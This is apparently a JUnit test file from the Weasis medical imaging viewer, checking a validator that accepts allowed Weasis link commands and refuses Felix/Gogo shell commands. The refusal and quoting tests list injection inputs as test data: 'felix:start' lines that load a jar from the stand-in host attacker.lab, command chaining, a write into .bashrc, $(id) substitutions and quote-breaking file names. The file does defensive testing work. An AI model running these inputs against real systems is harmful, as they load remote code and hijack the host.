/*
 * Copyright (c) 2026 Weasis Team and other contributors.
 *
 * This program and the accompanying materials are made available under the terms of the Eclipse
 * Public License 2.0 which is available at https://www.eclipse.org/legal/epl-2.0, or the Apache
 * License, Version 2.0 which is available at https://www.apache.org/licenses/LICENSE-2.0.
 *
 * SPDX-License-Identifier: EPL-2.0 OR Apache-2.0
 */
package org.weasis.pref;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;

class LinkCommandsTest {

  @ParameterizedTest
  @ValueSource(
      strings = {
        "dicom:get -w \"https://pacs.org/manifest?patientID=1&studyUID=1.2.3\"",
        "dicom:rs --url \"https://pacs.org/dicom-web\" -r \"patientID=12;3\" --query-ext \"&a=b\"",
        "dicom:get -l \"C:\\Users\\me\\DICOM\"",
        "dicom:get -l /home/me/dicom",
        "dicom:close --all",
        "dicom:rs --url \"https://pacs.org\" -r patientID=1 -r \"studyUID=1.2\"",
        "image:get -f 'https://host.org/a $b.png'",
        "weasis:ui -v",
        "dcmview2d:zoom -s 2.0",
        "acquire:patient -c \"<?xml version='1.0'?><patient/>\"",
        "  dicom:get -w \"https://host/x\"  "
      })
  void acceptsWeasisCommands(String command) {
    assertTrue(LinkCommands.refusal(command, LinkCommands.DEFAULT_SCOPES).isEmpty(), command);
  }

  @ParameterizedTest
  @ValueSource(
      strings = {
        "felix:start http://attacker.lab/evil.jar",
        "felix:bundlelevel -i 1",
        "felix:install http://attacker.lab/evil.jar",
        "gogo:gosh --login",
        "obr:deploy x",
        "config:export /tmp/x",
        "FELIX:start http://attacker.lab/evil.jar",
        "start http://attacker.lab/evil.jar",
        "($.context installBundle http://attacker.lab/evil.jar) start",
        "dicom:get -l x; felix:start http://attacker.lab/evil.jar",
        "dicom:get -l x && felix:start http://attacker.lab/evil.jar",
        "dicom:get -l x & felix:start http://attacker.lab/evil.jar",
        "dicom:get -l x | felix:start http://attacker.lab/evil.jar",
        "dicom:get -l (felix:start http://attacker.lab/evil.jar)",
        "dicom:get -l { felix:start http://attacker.lab/evil.jar }",
        "dicom:get -l $.context",
        "dicom:get -l \"${.context}\"",
        "dicom:get -l x > /home/user/.bashrc",
        "dicom:get -l x\nfelix:start http://attacker.lab/evil.jar",
        "dicom:get -l \"unterminated",
        "dicom:get=x",
        "dicom:get = felix:start http://attacker.lab/evil.jar",
        "dicom:get\t=felix:start http://attacker.lab/evil.jar",
        "dicom:get -l x =felix:start http://attacker.lab/evil.jar",
        "dicom:get\u2028x=felix:start http://attacker.lab/evil.jar",
        "dicom:get\u3000x=felix:start http://attacker.lab/evil.jar",
        "dicom:get -l x\u2028felix:start http://attacker.lab/evil.jar",
        "dicom:get -l x\u0085felix:start http://attacker.lab/evil.jar",
        "dicom:get -l x\n",
        "dicom:get -l x\r\n",
        "",
        "   "
      })
  void refusesShellCommandsAndSyntax(String command) {
    assertFalse(LinkCommands.refusal(command, LinkCommands.DEFAULT_SCOPES).isEmpty(), command);
  }

  /**
   * A path or URI quoted by {@link LinkCommands#quoteArgument} must, once placed after {@code
   * dicom:get -l}, be accepted by {@link LinkCommands#refusal}: it stays a single inert argument,
   * so a crafted file name cannot reach the Gogo shell.
   */
  @ParameterizedTest
  @ValueSource(
      strings = {
        "/home/me/study.dcm",
        "C:\\Users\\me\\DICOM\\study.dcm",
        "/tmp/with space/study.dcm",
        "/tmp/study$(id).dcm",
        "/tmp/a\";felix:start http://attacker.lab/evil.jar;\".dcm",
        "/tmp/a';felix:start http://attacker.lab/evil.jar;'.dcm",
        "/tmp/O'Brien$(whoami).dcm",
        "/tmp/${.context}.dcm",
        "https://pacs.org/manifest?a=1&b=2",
      })
  void quotedArgumentStaysOneAcceptedArgument(String value) {
    String quoted = LinkCommands.quoteArgument(value).orElseThrow();
    assertTrue(
        LinkCommands.refusal("dicom:get -l " + quoted, LinkCommands.DEFAULT_SCOPES).isEmpty(),
        quoted);
  }

  @org.junit.jupiter.api.Test
  void quoteArgumentRejectsControlOddWhitespaceNullAndEmpty() {
    assertTrue(LinkCommands.quoteArgument(null).isEmpty());
    assertTrue(LinkCommands.quoteArgument("").isEmpty());
    for (String value :
        new String[] {
          "/tmp/a\nb.dcm",
          "/tmp/a\tb.dcm",
          "/tmp/a\rb.dcm",
          "/tmp/a\u2028b.dcm",
          "/tmp/a\u0000b.dcm"
        }) {
      assertTrue(LinkCommands.quoteArgument(value).isEmpty(), value);
    }
  }

  @Test
  void aCommandThatOpensFilesIsMarkedOnce() {
    String marked = LinkCommands.markAsLink("dicom:get -l '/a b.dcm'");
    assertEquals("dicom:get --link -l '/a b.dcm'", marked);
    assertEquals(marked, LinkCommands.markAsLink(marked));
    assertEquals("Dicom:GET --link\t-l x", LinkCommands.markAsLink(" Dicom:GET\t-l x"));
    assertEquals("dicom:close --all", LinkCommands.markAsLink("dicom:close --all"));
    assertTrue(LinkCommands.refusal(marked, LinkCommands.DEFAULT_SCOPES).isEmpty());
  }
}
